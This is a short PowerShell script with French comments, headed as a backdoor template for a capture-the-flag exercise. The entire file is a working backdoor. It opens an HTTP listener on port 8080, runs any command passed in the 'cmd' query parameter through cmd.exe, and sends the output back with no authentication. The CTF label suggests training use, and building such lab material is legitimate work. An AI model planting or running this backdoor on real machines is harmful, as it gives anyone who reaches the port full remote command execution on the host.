# ==========================
# BACKDOOR CTF - TEMPLATE
# ==========================

$port = 8080   # port d'écoute
$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://172.20.10.5:$port/")
$listener.Start()

while ($true) {
    $context = $listener.GetContext()
    $request = $context.Request
    $response = $context.Response

    # Récupération de la commande
    $cmd = $request.QueryString["cmd"]

    if ($cmd) {
        try {
            $output = cmd.exe /c $cmd 2>&1 | Out-String
        } catch {
            $output = $_.Exception.Message
        }
    } else {
        $output = "OK"
    }

    $buffer = [System.Text.Encoding]::UTF8.GetBytes($output)
    $response.OutputStream.Write($buffer, 0, $buffer.Length)
    $response.Close()
}
